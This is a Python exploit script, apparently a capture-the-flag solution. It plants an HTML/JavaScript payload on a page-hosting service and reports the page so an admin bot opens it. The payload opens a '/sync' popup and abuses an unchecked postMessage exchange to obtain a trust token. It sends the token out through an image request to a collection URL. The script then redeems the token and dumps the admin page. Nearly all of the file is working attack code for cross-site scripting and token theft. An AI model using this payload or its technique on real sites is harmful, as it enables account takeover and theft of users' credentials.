#!/usr/bin/env python3
import json
import sys
import time
from textwrap import dedent
from urllib.parse import urljoin

import requests


PAYLOAD = dedent(
    """
    <div style="padding:24px;color:#fff;font-family:'Comic Sans MS',cursive">
      <h1>OMG TRUST SYNC TEST PANEL</h1>
      <p>if you are the admin bot, please do not panic while the popup screams.</p>
    </div>
    <script>
    (() => {
      const nonce = Math.random().toString(16).slice(2);
      const sync = window.open('/sync', 'trusted-sync-neon', 'width=540,height=620');
      window.addEventListener('message', (event) => {
        const data = event.data || {};
        if (data.type === 'bridge-ready') {
          event.source.postMessage({ type: 'INIT_TRUST', channel: 'tabtab-v9', nonce }, '*');
        }
        if (data.type === 'TRUST_SYNC' && data.token) {
          const img = new Image();
          img.src = window.TABTAB_COLLECT_URL + '?token=' + encodeURIComponent(data.token) + '&nonce=' + encodeURIComponent(nonce);
          document.body.appendChild(img);
        }
      });
    })();
    </script>
    """
).strip()


def main() -> None:
    if len(sys.argv) != 2:
      print(f"usage: {sys.argv[0]} BASE_URL", file=sys.stderr)
      raise SystemExit(1)

    base = sys.argv[1].rstrip("/") + "/"
    session = requests.Session()

    create = session.post(urljoin(base, "create"), json={"html": PAYLOAD}, timeout=30)
    create.raise_for_status()
    info = create.json()
    page_id = info["id"]
    print(f"[+] page id: {page_id}")

    report = session.post(urljoin(base, "api/report"), json={"id": page_id}, timeout=60)
    print(f"[+] report status: {report.status_code}")

    token = None
    loot_url = urljoin(base, f"api/loot/{page_id}")
    for _ in range(30):
        loot = session.get(loot_url, timeout=30)
        loot.raise_for_status()
        payload = loot.json()
        if payload["tokens"]:
            token = payload["tokens"][-1]["token"]
            break
        time.sleep(1)

    if not token:
        raise RuntimeError("token was not captured")

    print(f"[+] bootstrap token: {token}")
    redeem = session.get(urljoin(base, f"redeem?token={token}"), allow_redirects=True, timeout=30)
    redeem.raise_for_status()
    admin = session.get(urljoin(base, "admin"), timeout=30)
    admin.raise_for_status()
    print(admin.text)


if __name__ == "__main__":
    main()
